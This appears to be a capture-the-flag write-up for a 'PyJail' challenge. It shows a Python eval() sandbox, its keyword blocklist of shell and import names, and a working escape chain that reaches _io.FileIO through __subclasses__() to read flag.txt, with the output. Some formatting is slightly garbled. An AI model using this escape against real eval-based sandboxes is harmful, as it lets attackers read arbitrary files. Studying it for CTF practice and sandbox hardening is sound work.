# PyJail

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-DE5D6B876CC75483`
> Repository: turan-sec/cyberhackconf-2026-writeups
> Original path: misc/pyjail/README.md
> Source: https://github.com/turan-sec/cyberhackconf-2026-writeups/blob/dfe53e6f25be99e66c21152e77343fad0cd1f590/misc/pyjail/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Unknown
**Difficulty:** 

## Description

We've built a Python REPL with dangerous builtins blocked. Can you still read the flag? nc 4447 Attachment: pyjail.py (source given to players)

## Concept

Python eval() jail with extended string keyword blocklist Blocked paths: getattr, builtins, globals, string concat bypass Python MRO and subclasses() traversal as an escape route _io.FileIO as a way to open files without the open builtin Understanding which builtins are still *available* even when their *names* are blocked Flag format: <REDACTED_FLAG> (dynamic per container)

## Objective

Reproduce the documented solution for PyJail and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Challenge Overview
- Step 1 — Reconnaissance
- Step 2 — Python Object Model Escape
- Step 2 — Python Object Model Escape (command 2)

## Tools

netcat, python, file

## Phases

### analysis: Challenge Overview

A Python REPL runs on a remote server. Every expression is passed through eval(). Before evaluation, the input is checked for banned keywords. The goal: read flag.txt despite the filter. Server source (given to players):

```python
BANNED = [
    'import', 'open', 'os', 'exec', 'eval',
    'system', 'popen', 'subprocess',
    'breakpoint', 'compile',
    'getattr', 'setattr', '__builtins__', 'builtins',
    'globals', 'vars', 'locals', '__import__',
]

result = eval(line, {"__builtins__": __builtins__}, {})
```

### recon: Step 1 — Reconnaissance

All direct routes to builtins are blocked. builtins is blocked as a name, getattr is blocked, globals/vars/locals are blocked. However, builtins is still passed in as the context — meaning every builtin function still exists in the eval environment. We just can't name* it directly.

```bash
nc  4447
=== PyJail v1 ===
Some builtins have been blocked. Flag is in flag.txt.
>>> 1+1
2
>>> open('flag.txt')
[!] 'open' is blocked.
>>> getattr(__builtins__, 'open')
[!] 'getattr' is blocked.
>>> __builtins__
[!] '__builtins__' is blocked.
>>> globals()
[!] 'globals' is blocked.
```

### analysis: Step 2 — Python Object Model Escape

Python's object system provides an alternative route. Every object has a class, every class has bases, and every class has subclasses(). The chain from any tuple literal to object: object.subclasses() returns every class that directly inherits from object. Among those is _io._IOBase. Following the inheritance tree: None of these class names contain any banned keyword.

```python
()              # a tuple
().__class__    # 
().__class__.__bases__[0]   #
```

**Expected:** returns every class that directly inherits from object.

### analysis: Step 2 — Python Object Model Escape (command 2)

Python's object system provides an alternative route. Every object has a class, every class has bases, and every class has subclasses(). The chain from any tuple literal to object: object.subclasses() returns every class that directly inherits from object. Among those is _io._IOBase. Following the inheritance tree: None of these class names contain any banned keyword.

Documented artifact:
object
  └─ _IOBase
       └─ _RawIOBase
            └─ FileIO    ← can open a file by path (no 'open' needed)

**Expected:** returns every class that directly inherits from object.

### exploitation: Step 3 — Build the Exploit

Walk the chain in a single nested comprehension: Verify none of the substrings trigger a ban: subclasses — not in BANNED ✓ _IOBase, _RawIOBase, FileIO — not in BANNED ✓ 'flag.txt' — not in BANNED ✓

**Expected:** [a for a in
  [b for b in
    [c for c in ().__class__.__bases__[0].__subclasses__()
      if c.__name__ == '_IOBase'][0].__subclasses__()
    if b.__name__ == '_RawIOBase'][0].__subclasses__()
  if a.__name__ == 'FileIO'][0]('flag.txt').read()

### analysis: Step 4 — Run

FileIO returns bytes; the flag is wrapped in b'...'. Decode to get the plain string. Automated:

Documented artifact:
>>> [a for a in [b for b in [c for c in ().__class__.__bases__[0].__subclasses__() if c.__name__=='_IOBase'][0].__subclasses__() if b.__name__=='_RawIOBase'][0].__subclasses__() if a.__name__=='FileIO'][0]('flag.txt').read()
b'<REDACTED_FLAG>\n'

**Expected:** returns bytes; the flag is wrapped in b'.

### analysis: Step 4 — Run (command 2)

FileIO returns bytes; the flag is wrapped in b'...'. Decode to get the plain string. Automated:

```python
$ python3 solve.py  4447
[+] Flag: <REDACTED_FLAG>
```

**Expected:** returns bytes; the flag is wrapped in b'.

## Source

- Repository: `turan-sec/cyberhackconf-2026-writeups`
- Path: `misc/pyjail/README.md`
- Commit: `dfe53e6f25be99e66c21152e77343fad0cd1f590`
- URL: https://github.com/turan-sec/cyberhackconf-2026-writeups/blob/dfe53e6f25be99e66c21152e77343fad0cd1f590/misc/pyjail/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
